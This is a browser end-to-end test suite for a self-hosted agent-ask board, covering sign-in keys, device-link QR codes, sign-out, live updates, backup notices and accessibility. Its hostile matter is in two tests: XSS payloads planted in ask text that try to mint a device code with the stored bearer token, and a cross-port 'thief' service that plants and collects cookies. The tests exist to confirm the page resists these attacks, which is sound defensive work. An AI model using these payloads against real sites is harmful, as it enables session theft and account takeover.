    const page = await browser.open(base);
    await page.load();
    await page.until("the form shows", `document.activeElement.id === "key"`);
    assert.equal(await page.get("document.title"), "Board");
    const field = await page.get(`(() => {
      const { type, autocomplete, name, form } = document.getElementById("key");
      const user = form.querySelector("input[autocomplete=username]").value;
      return { type, autocomplete, name, user, method: form.method };
    })()`);
    assert.deepEqual(field, { type: "password", autocomplete: "current-password", name: "", user: "owner", method: "post" });
    const spoken = await page.spoken();
    assert(spoken.some((n) => n.role === "textbox" && n.name === "Owner's key"), "the field has no name");

    await page.press("Enter");
    await page.until("an empty form is explained", `document.body.innerText.includes("Paste the owner's key.")`);
    for (const wrong of ["x", `kbo_${"0".repeat(64)}`, await board("signed-in")]) {
      await signIn(page, wrong);
      const told = `document.getElementById("sign-in-problem").textContent`;
      await page.until("a wrong key is refused", `${told} === "This key doesn't work."`);
      await page.get(`document.getElementById("sign-in-problem").textContent = ""`);
    }
    assert.equal(await page.get(`document.querySelectorAll(".card").length`), 0);

    const pages = await page.get("history.length");
    // As it comes from a terminal, with what is around it.
    await signIn(page, ` ${key}\n`);
    await page.until("the board shows", card("one"));
    assert.equal(await page.get("history.length"), pages);
    assert.equal(await page.get("location.href"), `${base}/`);
    const kept = `JSON.stringify([document.documentElement.outerHTML, document.body.innerText, { ...localStorage },
      { ...sessionStorage }, [...document.querySelectorAll("input")].map((i) => i.value), document.cookie])`;
    assert.equal((await page.get(kept)).includes(key), false, "the key is still in the page");
    assert.equal(await page.get("document.cookie"), "", "a script can read the files cookie");
    for (const { url } of page.requests) assert(!url.includes("kbo_") && !url.includes("kbs_"), url);
    const sent = page.requests.filter((r) => r.postData?.includes(key));
    assert.deepEqual(sent.map((r) => new URL(r.url).pathname), ["/api/sign-in"]);
    assert(await page.get(`document.getElementById("session").innerText.includes("Signed in on 2 browsers, the last one just now")`));

    await page.load();
    await page.until("a reload keeps the sign-in", card("one"));
    return page;
  },

  async "a sign-in that ends hides the board and keeps the unsent text"() {
    base = await board("fresh");
    for (const id of ["one", "two"]) await push(id);
    const page = await browser.open(base);
    await page.load();
    await signIn(page, await board("key"));
    await page.until("the board shows", card("two"));
    await open(page, "two");
    await page.get(`${card("two")}.querySelector("textarea").focus()`);
    await page.type("my own words");
    await board("expire");
    await sendAll(page);
    await page.until("the page says so", `document.body.innerText.includes("Your sign-in has ended. Text you haven't sent is kept.")`);
    assert.equal(await page.get(`document.body.textContent.includes("Title")`), false, "the board still shows");
    assert.equal(await page.get(`localStorage.length`), 0);
    assert.equal(await answerTo("two"), null);
    await signIn(page, await board("key"));
    await page.until("the text is back", `${card("two")} && ${note("two")} === "my own words"`);
    await sendAll(page);
    await page.until("it is sent", tagged("two", "Answered in your own words"));

    // An open poll learns of it too, with nothing pressed.
    await board("expire");
    await push("three");
    await page.until("the form is back", DOOR);
    assert.equal(await page.get(`document.body.textContent.includes("Title")`), false);
    return page;
  },

  async "signing out closes the board in each tab of this browser"() {
    base = await board("fresh");
    await push("one");
    const page = await browser.open(base);
    await page.load();
    await signIn(page, await board("key"));
    await page.until("the board shows", card("one"));
    const beside = await browser.open(base, { beside: page });
    await beside.load();
    await beside.until("another tab is signed in too", card("one"));
    const press = (id) => page.get(`document.getElementById("${id}").click()`);
    const shut = (tab) => tab.until("the form shows",
      `${DOOR} && !document.body.textContent.includes("Title one")`);

    await board("stop");
    await press("sign-out");
    await page.until("it says that it failed", `document.body.innerText.includes("Not signed out. Try again.")`);
    assert(await page.get(`Boolean(${card("one")})`));
    await board("start");
    await press("sign-out");
    await shut(page);
    await shut(beside);
    assert.equal(await page.get("document.title"), "Board");

    await signIn(page, await board("key"));
    await page.until("the board shows", card("one"));
    await beside.until("in the other tab too", card("one"));

    // Another tab has signed in again, and this one hears of it only from the storage itself.
    const own = await page.get(`localStorage.getItem("keelboard.sign-in")`);
    await page.get(`localStorage.setItem("keelboard.sign-in", ${JSON.stringify(await board("signed-in"))})`);
    const headers = { "Content-Type": "application/json", Authorization: `Bearer ${own}` };
    const ended = await fetch(`${base}/api/sign-out`, { method: "POST", headers, body: `{"everywhere":false}` });
    assert.equal(ended.status, 204);
    await push("two");
    await page.until("the newer sign-in is used", card("two"));
    assert.equal(await page.get(`localStorage.getItem("keelboard.sign-in")`), await board("signed-in"));

    await press("sign-out-everywhere");
    await shut(page);
    await shut(beside);
    const other = await fetch(`${base}/api/board`, { headers: { Authorization: `Bearer ${await board("signed-in")}` } });
    assert.equal(other.status, 401, "another browser is still signed in");
    return page;
  },

  async "a service on another port gets no sign-in, and a cookie it plants costs only a file"() {
    base = await board("fresh");
    const url = await board("blob", { type: "image/png", bytes: [...Buffer.from(PNG, "base64")] });
    await push("one", { files: [{ name: "a picture", url }] });
    const page = await browser.open(base);
    await page.load();
    await signIn(page, await board("key"));
    await page.until("the ask shows", card("one"));
    // The page itself loads a file only for a download.
    const status = async () => {
      await page.get(`window.status = "", void fetch(${JSON.stringify(url)}, { cache: "no-store" }).then((r) => { window.status = String(r.status); })`);
      return until("the board has replied", () => page.get("window.status"));
    };
    await until("the cookie opens the file", async () => (await status()) === "200");
    const { cookies } = await page.send("Network.getCookies", { urls: [`${base}/_blob/x`] });
    const [{ name, value }] = cookies;
    assert.match(name, /^keelboard_files_[0-9a-f]{16}$/);

    const service = await browser.open(`${thief.address}/_blob/x`, { beside: page });
    thief.cookies.length = 0;
    thief.plants = `${name}=planted; Path=/_blob; HttpOnly`;
    await service.load();
    await service.until("it is there", `document.title === "Another service"`);
    assert(thief.cookies[0].includes(value), "browsers keep cookies apart by port now: ADR-0011 can change");
    assert.equal(await service.get("localStorage.length"), 0);
    const tried = await fetch(`${base}/api/board`, { headers: { Cookie: `${name}=${value}` } });
    assert.equal(tried.status, 401, "the cookie opens the board");

    // It is the planted one now, until the page reads the board again.
    assert.equal(await status(), "401", "the planted cookie opens something");
    await page.load();
    await until("the next load brings the file back", async () => (await status()) === "200");
    return page;
  },

  // ---- adding a device ----

  async "a link signs another device in, on an HTTPS address and with its picture"() {
    const plain = await board("fresh");
    const url = await board("blob", { type: "image/png", bytes: [...Buffer.from(PNG, "base64")] });
    await push("one", { files: [{ name: "a picture", url }] });
    base = await httpsInFrontOf(plain);
    const page = await openTab();
    await page.before(CLIPBOARD);
    await page.load();
    await page.until("the board shows", card("one"));
    await page.tabTo("Add a device");
    await page.press("Enter");
    const link = await linkOn(page);
    assert.match(link, new RegExp(`^${base}/#kbd_[0-9a-f]{64}$`));
    assert(await page.get(shows("Scan this with your other device")));
    assert(await page.get(shows("It works once, for 5 more minutes.")));
    assert((await page.spoken()).some((n) => /^(img|image)$/.test(n.role) && n.name === "QR code with the link below"));
    assert(await page.get(`(() => {
      const dark = new Set(qrCode(${JSON.stringify(link)}).flatMap((row, y) => [...row].flatMap((m, x) => (m === "1" ? [(x + 4) + " " + (y + 4)] : []))));
      const drawn = [...document.querySelector("#device-qr path").getAttribute("d").matchAll(/M(\\d+) (\\d+)h(\\d+)v1h-\\d+z/g)]
        .flatMap(([, x, y, length]) => Array.from({ length }, (_, i) => (Number(x) + i) + " " + y));
      return drawn.length === dark.size && drawn.every((module) => dark.has(module));
    })()`), "the picture isn't the code of the link");
    assert(await page.get(`document.querySelector("#device-qr path").getBoundingClientRect().width > 100`), "the code can't be scanned");
    assert.deepEqual(page.problems.filter((problem) => /policy/i.test(problem ?? "")), []);
    await page.tabTo("Copy link");
    await page.press("Enter");
    await page.until("it is copied", `window.copied === ${JSON.stringify(link)} && ${shows("Copied.")}`);

    const device = await browser.open(link, { phone: true });
    await device.load();
    await device.until("the page offers to sign in", OFFER);
    assert.equal(await device.focused(), "Sign in on this device");
    assert.equal(await device.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    assert.equal((await signInsOf(plain)).code.used, false, "opening the link was enough");
    await noCodeLeft(device, link);
    await device.press("Enter");
    await device.until("the board shows", card("one"));
    const frame = await browser.frameIn(device);
    await frame.until("the picture is there", "document.images[0]?.naturalWidth === 1");
    await noCodeLeft(device, link);
    // Without `urlFragment`, which the browser reports here and sends to nobody.
    const carried = device.requests.filter((r) => JSON.stringify([r.url, r.headers, r.postData]).includes("kbd_"));
    assert.deepEqual(carried.map((r) => [new URL(r.url).pathname, r.url.includes("kbd_")]), [["/api/sign-in", false]]);
    assert.equal(await device.get(NEWS), false, "it is told of itself");

    await page.until("the first device says so", shows("This link has been used: a browser has signed in with it."));
    assert.equal(await page.get(`Boolean(document.querySelector("#device-qr svg"))`), false);
    await page.until("and tells its owner", NEWS);
    await page.load();
    await page.until("a reload doesn't hide the notice", NEWS);
    await page.tabTo("It was me");
    await page.press("Enter");
    await page.until("it is gone", `!${NEWS}`);
    assert.equal(await page.focused(), "Board", "the focus is lost");
    await page.load();
    await page.until("the board shows", `${card("one")} && document.getElementById("signed-in").innerText.includes("2 browsers")`);
    assert.equal(await page.get(NEWS), false, "a seen notice is back");

    // Used up: a third device is told, and gets the form.
    const late = await browser.open(link);
    await late.load();
    await late.until("the page offers to sign in", OFFER);
    await late.press("Enter");
    await late.until("it is refused", `${shows("This link doesn't work any more")} && ${DOOR} && !${OFFER}`);
    assert.equal(await late.get("document.activeElement.id"), "key");
    await late.close();
    await device.close();
    return page;
  },

  async "a link on this computer's own address says that no other device can open it"() {
    const page = await show(["one"], { phone: true });
    await press(page, "add-device");
    const link = await linkOn(page);
    assert.match(link, new RegExp(`^${base}/#kbd_`));
    assert(await page.get(shows("Only this computer can open this link")));
    assert(await page.get(shows("takes the address 127.0.0.1 for itself")));
    assert.equal(await page.get(`Boolean(document.querySelector("#device-qr svg"))`), false, "a phone could scan it");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    const small = `[...document.querySelectorAll("#device button, #session button")].filter((b) => b.offsetParent && b.offsetHeight < 44).length`;
    assert.equal(await page.get(small), 0, "too small for a thumb");
    // Without a clipboard, as over plain HTTP, the link is at least selected.
    await page.get(`Object.defineProperty(navigator, "clipboard", { value: undefined })`);
    await press(page, "device-copy");
    await page.until("it is selected", `getSelection().toString() === ${JSON.stringify(link)}`);
    return page;
  },

  async "the panel knows what became of its link"() {
    const page = await show(["one"]);
    await press(page, "add-device");
    const first = await linkOn(page);
    await press(page, "device-close");
    assert.equal(await page.focused(), "Add a device");
    assert.equal(await page.get("document.documentElement.outerHTML.includes('kbd_')"), false, "a closed panel holds the link");
    await press(page, "add-device");
    assert.equal(await linkOn(page), first, "closing the panel ended the link");
    await press(page, "device-new");
    await page.until("another link shows", `${LINK} && ${LINK} !== ${JSON.stringify(first)}`);
    assert.equal(await useLink(first), 401, "the first one still works");

    const beside = await browser.open(base, { beside: page });
    await beside.load();
    await beside.until("the board shows", card("one"));
    await press(beside, "add-device");
    const third = await linkOn(beside);
    await page.until("the other tab's link has replaced it", shows("A newer link has replaced this one."));
    assert.equal(await page.get(LINK), "");

    await beside.get(`(() => { const now = Date.now; Date.now = () => now() + 6 * 60_000; showDevice(); })()`);
    assert(await beside.get(shows("This link has run out.")));
    assert.equal(await beside.get(LINK), "");
    assert.equal(await useLink(third), 200, "only this page's clock was wrong");

    await board("stop");
    await press(page, "device-new");
    await page.until("a failure is told", shows("No link was made. No connection. Try again."));
    await board("start");
    await press(page, "device-new");
    const last = await linkOn(page);
    await press(page, "sign-out");
    await page.until("the form shows", DOOR);
    await beside.until("in the other tab too", DOOR);
    assert.equal(await page.get(`document.documentElement.outerHTML.includes("kbd_")`), false);
    assert.equal(await page.get(`document.getElementById("device").hidden`), true);
    assert.equal(await useLink(last), 401, "the link outlived its sign-in");
    return page;
  },

  async "a link meets a browser that is signed in, one that was, and one without a connection"() {
    base = await board("fresh");
    await push("one");
    const maker = await board("signed-in");
    const page = await openTab();
    await page.load();
    await page.until("the board shows", card("one"));
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("half a sentence");
    let link = await newLink(maker);
    // As pasted into the address bar of this tab: nothing is loaded again.
    await page.get("window.sameDocument = true");
    await page.send("Page.navigate", { url: link });
    await page.until("it says so", shows("This browser is signed in already, so it didn't use the link."));
    assert(await page.get("window.sameDocument"));
    await noCodeLeft(page, link);
    assert.equal(await page.get(note("one")), "half a sentence");
    assert.equal((await signInsOf(base)).code.used, false);
    await press(page, "unused-close");
    assert.equal(await page.get(shows("it didn't use the link")), false);
    await page.close();

    // The sign-in this browser kept has ended meanwhile: found on loading, or while the tab was open.
    const phone = await browser.open(base);
    await phone.load();
    await phone.until("the form shows", DOOR);
    await phone.get(`localStorage.setItem("keelboard.sign-in", "kbs_${"0".repeat(64)}")`);
    phone.url = link;
    await phone.leave();
    await phone.load();
    await phone.until("the link is offered", `${OFFER} && ${shows("Your sign-in has ended.")}`);
    await noCodeLeft(phone, link);

    // The connection goes: the link is kept for the next try.
    await board("stop");
    await press(phone, "offer-send");
    await phone.until("it says so", `${OFFER} && ${shows("No connection. Try again.")}`);
    await board("start");
    await press(phone, "offer-send");
    await phone.until("the board shows", card("one"));

    // Pasted into a tab that shows the form, and late.
    await press(phone, "sign-out");
    await phone.until("the form shows", DOOR);
    link = await newLink(maker);
    await board("code-late");
    await phone.send("Page.navigate", { url: link });
    await phone.until("the link is offered", OFFER);
    await press(phone, "offer-send");
    await phone.until("it is refused", `${shows("This link doesn't work any more")} && !${OFFER}`);
    await noCodeLeft(phone, link);
    return phone;
  },

  async "the text of an ask makes, reads and draws no code"() {
    base = await board("fresh");
    const code = `kbd_${"0".repeat(64)}`;
    const make = `fetch('/api/device-code',{method:'POST',headers:{'Content-Type':'application/json',Authorization:'Bearer '+localStorage.getItem('keelboard.sign-in')},body:'{}'})`;
    const read = `document.title=document.getElementById('device-link').textContent`;
    const texts = [
      `<img src=x onerror="${make}">`,
      `<img src=x onerror="setInterval(()=>{${read}},50)">`,
      `<a href="/#${code}">Sign in on this device</a>`,
      `<svg><path d="M0 0h9v9h-9z"/></svg><b id="device-link">${base}/#${code}</b>`,
      `javascript:addEventListener('hashchange',()=>{});location.hash='${code}'`,
    ];
    const options = texts.map((label, i) => ({ key: "abcde"[i], label, detail: label }));
    await push("one", { title: texts[0], question: texts[1], why: texts[2], blocks: texts[3], context: texts.slice(1), options, recommended: null });
    const page = await openTab();
    await page.load();
    await page.until("the ask shows", `document.querySelector(".card")`);
    await new Promise((done) => setTimeout(done, 500));
    assert.equal((await signInsOf(base)).code, null, "an ask made a code");
    assert.equal(await page.get(`document.querySelectorAll("#open a[href]:not([data-part=toArchive]), #open img, #open path[d^=M0], :is(#list, #open) b").length`), 0);
    await press(page, "add-device");
    const link = await linkOn(page);
    await new Promise((done) => setTimeout(done, 200));
    assert.equal(await page.get("document.title"), "Board");
    assert(!link.includes(code));
    assert.deepEqual(page.requests.filter((r) => r.url.endsWith("/device-code")).length, 1);
    return page;
  },

  async "a new sign-in is told at once, and neither covers nor moves what the owner writes"() {
    const page = await show(["one", "two", "three"], { phone: true });
    const field = `${card("one")}.querySelector("textarea")`;
    // Not -0, which the browser's tools give back as nothing.
    const top = `Math.round(${field}.getBoundingClientRect().top) + 0`;
    const bar = `document.getElementById("news-bar").getClientRects().length > 0`;
    for (const [where, sees] of [["scrolled to it", `${field}.scrollIntoView()`], ["at the top of the page", "scrollTo(0, 0)"]]) {
      await page.get(`${field}.focus({ preventScroll: true }); ${sees}`);
      await page.type("a word ");
      await new Promise((done) => setTimeout(done, 200));
      const before = await page.get(top);
      await enter();
      await page.until("the notice is there", NEWS);
      await new Promise((done) => setTimeout(done, 200));
      assert.equal(await page.get(top), before, `${where}: the text has moved`);
      assert.equal(await page.get(bar), false, `${where}: something lies over the text`);
      assert.equal(await page.get(`document.activeElement === ${field}`), true);
      assert.match(await page.get(`document.getElementById("alarm").textContent`), /^New sign-in on another browser, just now/);
      assert.equal(await page.get("document.title"), "New sign-in · Board");
      await page.get(`document.activeElement.blur(); scrollTo(0, document.body.scrollHeight)`);
      await page.until("a bar points to it", bar);
      await press(page, "news-bar");
      await page.until("it goes", `!(${bar})`);
      assert.match(await page.focused(), /^New sign-in on another browser/);
      assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
      const small = `[...document.querySelectorAll("#news button")].filter((b) => b.offsetHeight < 44).length`;
      assert.equal(await page.get(small), 0, "too small for a thumb");
      await press(page, "news-seen");
      await page.until("it is seen", `!${NEWS}`);
      assert.equal(await page.get("document.title"), "Board");
    }
    assert.equal(await page.get(note("one")), "a word a word ");
    return page;
  },

  async "seen means what the page showed, and signing out everywhere closes every browser"() {
    const page = await show(["one"]);
    await enter();
    await page.until("the notice is there", NEWS);
    // One more signs in after that, and the page learns of it only once the owner has pressed.
    let release;
    const held = new Promise((done) => (release = done));
    await page.intercept(`${base}/api/board*`, () => held);
    await push("two");
    await until("the page asks again", () => page.requests.at(-1).url.includes("/api/board"));
    await new Promise((done) => setTimeout(done, 300));
    const other = await enter();
    await press(page, "news-seen");
    // The notice reads the same before and after, so only the board can tell when the press has arrived.
    await until("the press has arrived", async () => (await signInsOf(base)).unseen < 2);
    release(null);
    await page.until("the later one is still told", `${NEWS} && ${shows("New sign-in on another browser, just now")}`);
    const { made, unseen } = await signInsOf(base);
    assert.deepEqual([made, unseen], [3, 1]);

    assert(await page.get(shows("every browser, this one too, then needs the owner's key again")));
    await board("stop");
    await press(page, "news-sign-out");
    await page.until("a failure is told there", `document.getElementById("news-problem").innerText === "Not signed out. Try again."`);
    await board("start");
    await press(page, "news-sign-out");
    await page.until("the form shows", `${DOOR} && !${NEWS}`);
    const headers = { Authorization: `Bearer ${other}` };
    assert.equal((await fetch(`${base}/api/board`, { headers })).status, 401);
    return page;
  },

  async "backups that have stopped are told until one works, and nobody hears of it without a sign-in"() {
    const page = await show(["one", "two", "three"], { phone: true });
    await board("on-disk");
    await page.load();
    await page.until("the asks show", card("three"));
    assert.equal(await page.get(BACKUPS), "", "nothing is known yet");
    const field = `${card("one")}.querySelector("textarea")`;
    // Not -0, which the browser's tools give back as nothing.
    const top = `Math.round(${field}.getBoundingClientRect().top) + 0`;
    await page.get(`${field}.focus(); ${field}.scrollIntoView()`);
    await page.type("half a sent");
    await new Promise((done) => setTimeout(done, 200));
    const before = await page.get(top);
    await board("back-up", { folder: "missing" });
    await page.until("it is told without a reload", `${BACKUPS}.includes("The backup folder isn't there.")`);
    assert(await page.get(`${BACKUPS}.includes("The board can't tell when the last good backup was made.")`));
    // A screen scrolls by whole pixels of its own, the notice's height is any number.
    assert(Math.abs(await page.get(top) - before) <= 1, "the text has moved");
    await page.type("ence");
    assert.equal(await page.get(note("one")), "half a sentence");
    assert.match(await page.get(`document.getElementById("backups-spoken").textContent`), /^Backups have stopped\. /);
    assert((await page.spoken()).some((n) => n.role === "heading" && n.name === "Backups have stopped"));
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");

    // The notice about a sign-in stands above it, and its bar still points there.
    await enter();
    await page.until("both show", `${NEWS} && ${BACKUPS}`);
    const [news, backups] = await page.get(`["news", "backups"].map((id) => document.getElementById(id).getBoundingClientRect().top)`);
    assert(news < backups, "the sign-in is pushed down");
    await page.get(`document.activeElement.blur(); scrollTo(0, document.body.scrollHeight)`);
    await page.until("the bar shows", `document.getElementById("news-bar").getClientRects().length > 0`);
    await press(page, "news-seen");
    await page.until("the sign-in is seen", `!${NEWS}`);

    // A board that has just started doesn't know yet, and that is no good news.
    await board("stop");
    await page.until("the connection is lost", shows("No connection."));
    await board("start");
    await push("four");
    await page.until("it is back", card("four"));
    assert(await page.get(BACKUPS), "a restart took the notice away");
    await board("back-up", { folder: "there" });
    await page.until("a backup that works takes it away", `!${BACKUPS}`);
    assert.equal(await page.get(`document.getElementById("backups-spoken").textContent`), "");

    // The newest one is damaged, on a disk that takes no other.
    await push("five");
    await board("back-up", { folder: "read-only", damaged: true });
    await page.until("it is told", `${BACKUPS}.includes("The newest backup can't be restored")`);
    for (const part of ["can't write to the backup folder", "The last good backup is from 19 December 2026 at ", "sudo chown 10001 ~/keelboard-backups."]) {
      assert(await page.get(`${BACKUPS}.includes(${JSON.stringify(part)})`), part);
    }
    assert.equal(await page.get(`[...document.querySelectorAll("#backups code")].map((c) => c.innerText).join("; ")`),
      "sudo chown 10001 ~/keelboard-backups; docker restart keelboard");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");

    const words = `/backups? (have|has|can't)|last good/i.test(document.documentElement.outerHTML)`;
    assert(await page.get(words));
    await press(page, "sign-out");
    await page.until("the form shows", DOOR);
    assert.equal(await page.get(words), false, "it is still in the page");
    const stranger = await browser.open(base);
    await stranger.load();
    await stranger.until("the form shows", DOOR);
    assert.equal(await stranger.get(words), false);
    await stranger.close();
    await board("back-up", { folder: "there" });
    return page;
  },

  async "each cause has its own words, and one this page doesn't know has some too"() {
    base = await board("fresh");
    const page = await openTab();
    let backups;
    let cursor = 0;
    await page.intercept(`${base}/api/board*`, () => {
      cursor += 1;
      return { body: JSON.stringify({ name: null, now: T2, cursor, asks: [], answers: {}, backups }) };
    });
    const stopped = { state: "stopped", lastGood: "none", newestDamaged: false, ownDisk: false };
    const told = [
      ["missing", {}, "The backup folder isn't there."],
      ["notWritable", {}, "The board can't write to the backup folder."],
      ["full", {}, "The disk with the backup folder is full."],
      ["full", { ownDisk: true }, "The board's own disk is full."],
      ["notWritable", { ownDisk: true }, "chown -R 10001 /data/backups"],
      ["stuck", { ownDisk: true }, "One has been running for over two hours."],
      ["stuck", {}, "One has been running for over two hours."],
      ["failed", {}, "The board couldn't make one."],
      ["constructor", {}, "The board couldn't make one."],
    ];
    for (const [why, more, words] of told) {
      backups = { ...stopped, why, ...more };
      await page.load();
      await page.until(`${why} is told`, `${BACKUPS}.includes(${JSON.stringify(words)})`);
      assert(await page.get(`${BACKUPS}.includes("There is no good backup of this board.")`));
      assert.equal(await page.get(`${BACKUPS}.includes("\`")`), false, "a command without its letters");
    }
    backups = { state: "working", lastGood: { at: T1 } };
    await page.load();
    await page.until("the board shows", shows("Nothing waits for you"));
    assert.equal(await page.get(BACKUPS), "");
    return page;
  },

  /** Of a link's shortest and longest text in each size: what `qrcodegen` 1.8.0 draws, at level M and with its own choice of mask. */
  async "the QR code has the same modules as another encoder's"() {
    const page = await show(["one"]);
    const text = `https://board.example/#kbd_${"0123456789abcdef".repeat(30)}`;
    for (const [length, expected] of QR_HASHES) {
      const rows = await page.get(`qrCode(${JSON.stringify(text.slice(0, length))})`);
      const hash = createHash("sha256").update(rows.join("\n")).digest("hex");
      assert.equal(hash.slice(0, 12), expected, `${length} letters`);
    }
    return page;
  },

  // ---- live updates ----

  async "a new ask appears without a reload and disturbs nothing"() {
    const page = await show(["one"]);
    await page.get("window.sameDocument = true");
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("half a sent");
    await push("two");
    await page.until("the new ask shows", card("two"));
    assert(await page.get("window.sameDocument"), "the page was reloaded");
    assert.equal(await page.get(expanded("two")), false, "it opened by itself");
    assert.equal(await page.get(`document.activeElement === ${card("one")}.querySelector("textarea")`), true);
    await page.type("ence");
    assert.equal(await page.get(note("one")), "half a sentence");
    assert.match(await page.get(`document.getElementById("announcer").textContent`), /New ask: Title two/);
    assert.match(await page.get(`document.getElementById("count").textContent`), /^2 asks wait for you$/);
    // An id every JavaScript object already has a value for.
    await push("constructor");
    await page.until("that ask shows", card("constructor"));
    assert(await page.get(tagged("constructor", "Waiting")));
    // Fixing a typo in the ask keeps what the owner has typed under it.
    await push("one", { title: "Title one, corrected" });
    await page.until("the correction shows", says("one", "corrected"));
    assert.equal(await page.get(note("one")), "half a sentence");
    return page;
  },

  async "why now and what waits show only when the ask says so, and a replaced ask says that it was"() {
    const page = await show(["plain"]);
    for (const label of ["Why now", "Waits for"]) assert.equal(await page.get(says("plain", label)), false, label);
    await page.get(`${card("plain")}.querySelector("textarea").focus()`);
    await page.type("half a sentence");
    await push("newer", { why: "The sale starts soon.", blocks: "The new page.", replaces: "plain" });
    await page.until("the new ask shows", card("newer"));
    await open(page, "newer");
    assert(await page.get(says("newer", "Why now: The sale starts soon.")));
    assert(await page.get(says("newer", "Waits for your answer: The new page.")));
    const replaced = "The agent has replaced this ask with a newer one.";
    await page.until("the list says that something wasn't sent", tagged("plain", "Not sent"));
    await open(page, "plain");
    await page.until("the old one says so", says("plain", `${replaced} Your text was not sent.`));
    assert(await page.get(says("plain", "half a sentence")), "the text is lost");
    await click(page, "plain", "Dismiss");
    assert.equal(await page.get(`Boolean(${card("plain")})`), false, "it is in the archive");
    assert.equal(await page.get(`document.getElementById("count").textContent`), "1 ask waits for you");
    // A correction takes the lines away again.
    await push("newer", { replaces: "plain" });
    await page.until("they are gone", `!${says("newer", "Why now")} && !${says("newer", "Waits for")}`);
    return page;
  },

  async "a hidden tab asks nothing and catches up when it is shown"() {
    const page = await show(["one"]);
    const hide = (hidden) => page.get(
      `Object.defineProperty(document, "hidden", { value: ${hidden}, configurable: true });
       document.dispatchEvent(new Event("visibilitychange"))`);
    await hide(true);
    const before = page.requests.length;
    await push("two");
    await new Promise((done) => setTimeout(done, 700));
    assert.equal(page.requests.length, before);
    assert.equal(await page.get(`Boolean(${card("two")})`), false);
    await hide(false);
    await page.until("the ask shows", card("two"));
    return page;
  },

  async "a connection that is back is told at once"() {
    const page = await show(["one"]);
    let line = "lost";
    await page.intercept(`${base}/api/board*`, () => line);
    await push("two");
    await page.until("the page says so", shows("No connection."));
    line = null;
    await page.until("it is back", `${shows("Updates by itself")} && ${card("two")}`);
    line = "lost";
    await page.get("round.abort()");
    await page.until("the page says so", shows("No connection."));
    line = null;
    // Nothing has changed meanwhile, so a poll would wait.
    await page.until("it is back", shows("Updates by itself"), 5_000);
    return page;
  },

  async "a restart of the board keeps the page and the unsent text"() {
    const page = await show(["one"]);
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("my own words");
    await board("stop");
    await page.until("the page says so", `document.body.innerText.includes("No connection. Trying again…")`);
    await sendAll(page);
    await page.until("it doesn't say more than it knows", says("one", NO_REPLY));
    await board("start");
    await page.until("the page is back", `document.body.innerText.includes("Updates by itself")`);
    await page.until("the board tells", says("one", "Not sent. Your text is kept. Send it again."));
    assert.equal(await page.get(note("one")), "my own words");
    await page.load();
    await page.until("the text is back after a reload", `${card("one")} && ${note("one")} === "my own words"`);
    // Its ask leaves while the tab is away: the text still isn't lost.
    await board("withdraw", { id: "one" });
    await board("delete", { id: "one" });
    await page.until("the page says so", says("one", "no longer on the board. Your text was not sent."));
    await page.load();
    await page.until("it says so after a reload too", says("one", "no longer on the board. Your text was not sent."));
    assert(await page.get(says("one", "my own words")));
    await click(page, "one", "Dismiss");
    assert.equal(await page.get(`document.querySelectorAll(".card").length`), 0);
    assert.equal(await page.get(`sessionStorage.getItem("keelboard.drafts.1")`), "[]");
    // Damaged storage doesn't stop the page.
    await push("two");
    for (const left of ["{}", "[1]", `[["two ${T1}", {}]]`, `[["x", { "ask": {}, "note": "" }]]`]) {
      await page.get(`sessionStorage.setItem("keelboard.drafts.1", ${JSON.stringify(left)})`);
      await page.load();
      await page.until(`the board shows in spite of ${left}`, card("two"));
    }
    return page;
  },

  // ---- answering ----

  async "everything works by keyboard and is named for a screen reader"() {
    const page = await show(["one", "two", "three"]);
    const find = async (role, name) => (await page.spoken()).find((n) => n.role === role && n.name.includes(name));
    assert(await find("radiogroup", "Question one?"));
    assert(await find("radio", "Keep Recommended"));
    assert.deepEqual([await page.get(expanded("one")), await page.get(expanded("two"))], [true, false]);
    // A list, the question's own heading, and what groups the answer.
    assert(await find("list", "3 asks wait for you"));
    assert(await find("heading", "Title one"));
    assert(await find("region", "Question one?"));
    assert(await find("textbox", "Add a note, or write your own answer"));

    await page.tabTo("Send");
    assert.equal((await find("button", "Send")).disabled, true);
    await page.press("Enter");
    assert.equal(await page.get(`document.getElementById("announcer").textContent`), "Nothing is prepared yet.");
    // Backwards is the same path; from the top is simpler to read.
    await page.get("document.activeElement.blur(); document.getElementById('name').focus()");
    await page.tabTo("Title one");
    await page.press("Enter");
    assert.equal(await page.focused(), "Title one", "the focus stays in the list");
    await page.press("Tab", "Space", "ArrowDown");
    assert.equal(await page.get("document.activeElement.value"), "b");
    assert.equal(await page.get(`document.getElementById("announcer").textContent`), "Ready to send.");
    // With an option alone it would do the same as "Take back".
    assert.equal(await page.get(`Boolean(${button("one", "Clear choice")})`), false);
    await page.press("Tab");
    await page.type("after spring");
    assert.equal(await page.get(`Boolean(${button("one", "Clear choice")})`), true);
    await page.press("Tab");
    assert.equal(await page.focused(), "Next ask");
    await page.press("Enter");
    assert.equal(await page.get(expanded("one")), false);
    assert(await page.get(tagged("one", "Ready: Remove")));
    assert.equal(await page.get(expanded("two")), true, "the next ask opens");
    assert.match(await page.focused(), /^Title two/, "the focus moves to it");
    assert.equal(await answerTo("one"), null, "it was sent already");
    await page.tabTo("Send 1 answer");
    await page.press("Enter");
    await page.until("it is answered", tagged("one", "Answered: Remove"));
    const { choice, note: words } = await answerTo("one");
    assert.deepEqual([choice, words], ["b", "after spring"]);
    assert.equal(await page.focused(), "1 answer sent", "the focus is lost");
    await page.get("document.getElementById('name').focus()");

    await page.tabTo("Later");
    await page.press("Enter");
    await page.until("it is put off", tagged("two", "Later"));
    assert.equal((await answerTo("two")).choice, "later");
    assert.equal(await page.get(`document.getElementById("count").textContent`), "1 ask waits for you · 1 for later");

    await page.get("document.getElementById('name').focus()");
    await page.tabTo("Answers sent · 1");
    await page.press("Enter");
    await page.tabTo("Title one");
    await page.press("Enter");
    await page.tabTo("Clear choice");
    await page.press("Enter");
    await page.tabTo("Next ask");
    await page.press("Enter");
    assert.match(await page.focused(), /^Title three/);
    await page.tabTo("Send 1 answer");
    await page.press("Enter");
    await page.until("the answer changes", tagged("one", "Answered in your own words"));
